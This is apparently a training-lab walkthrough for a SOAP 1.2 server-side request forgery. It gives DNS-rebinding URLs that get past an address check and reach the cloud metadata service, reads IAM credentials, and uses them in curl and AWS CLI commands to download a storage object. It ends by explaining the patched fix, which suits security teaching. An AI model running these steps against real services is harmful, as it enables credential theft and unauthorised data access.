# SOAP-07 · The 1.2 binding

**Goal:** get the connectors role's credentials and download the newest object of `nexalink-soap-archive`.

## 1. Two bindings

Sign in at http://127.0.0.1:9080 as `maya.chen`, create an API key and open
http://127.0.0.1:9080/soap/MonitorService?wsdl. `CheckTarget` is offered on a SOAP 1.1 binding (`text/xml` with a
`SOAPAction` header) and a SOAP 1.2 binding (`application/soap+xml; action="urn:nexalink:monitor#CheckTarget"`). It
returns `Status`, `HttpStatus`, `ResponseTimeMs` and `Snippet`, the first 2 KB of the answer.

On either binding, `http://169.254.169.254/latest/meta-data/` is refused. On 1.1 the fault is *We couldn't fetch that
URL.*; on 1.2 it is *That target is on a private network.*, a different message from different code.

## 2. Check, then resolve again

The 1.2 code resolves the target's name, checks that address and then lets the HTTP client resolve the name again.
The exploit server's DNS answers `<label>.<a-b-c-d>.<w-x-y-z>.rebind.oast.test` with `a.b.c.d` the first time and
`w.x.y.z` after that, with TTL 0. Send a SOAP 1.2 `CheckTarget` (with your WS-Security UsernameToken in the header) for:

```
http://r1.203-0-113-10.169-254-169-254.rebind.oast.test/latest/meta-data/iam/security-credentials/
```

The check sees 203.0.113.10, a public address; the connection goes to 169.254.169.254. `Snippet` is the role name,
`nexalink-connectors-svc`. Use a fresh label for every request (each name rebinds once):

```
http://r2.203-0-113-10.169-254-169-254.rebind.oast.test/latest/meta-data/iam/security-credentials/nexalink-connectors-svc
```

`Snippet` now holds `AccessKeyId`, `SecretAccessKey` and `Token`.

## 3. Use the credentials

The range's object storage is at http://127.0.0.1:9080/storage/ (AWS Signature Version 4, region `eu-west-2`,
path-style). With curl:

```
curl --aws-sigv4 "aws:amz:eu-west-2:s3" --user "$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY" \
  -H "x-amz-security-token: $AWS_SESSION_TOKEN" "http://127.0.0.1:9080/storage/nexalink-soap-archive?list-type=2"
curl --aws-sigv4 "aws:amz:eu-west-2:s3" --user "$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY" \
  -H "x-amz-security-token: $AWS_SESSION_TOKEN" http://127.0.0.1:9080/storage/nexalink-soap-archive/archive/2026-12/soap-messages.xml
```

The listing shows `archive/2026-12/soap-messages.xml` as the newest object. With the AWS CLI:
`aws --endpoint-url http://127.0.0.1:9080/storage --region eu-west-2 s3 cp s3://nexalink-soap-archive/archive/2026-12/soap-messages.xml -`
(with the three values exported as `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY` and `AWS_SESSION_TOKEN`).

Storage served the newest object to credentials minted for your SOAP 1.2 check, and the academy marks the lab solved.

## In the patched build

Both bindings use `safeFetch`: the name is resolved once, the answer is checked and the connection is pinned to it.
The first request connects to 203.0.113.10 (the exploit server, which has no metadata), and a second request with the
same name resolves to 169.254.169.254 and is refused. The academy records *blocked*.
